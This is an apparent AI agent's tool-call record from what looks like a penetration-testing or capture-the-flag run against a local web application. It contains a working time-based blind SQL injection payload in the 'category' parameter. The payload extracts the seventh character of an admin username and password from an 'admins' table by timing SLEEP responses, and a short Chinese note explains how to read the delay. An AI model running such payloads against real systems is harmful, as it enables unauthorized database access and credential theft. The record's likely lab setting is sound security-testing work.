# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则第7字符确认为j(106), 否则需重新评估范围","directly_call_identifier":"sqli_time_blind_char7_confirm_j","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),7,1))=106,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"identifier":"sqli_char7_confirm","next_movements":[]}
```

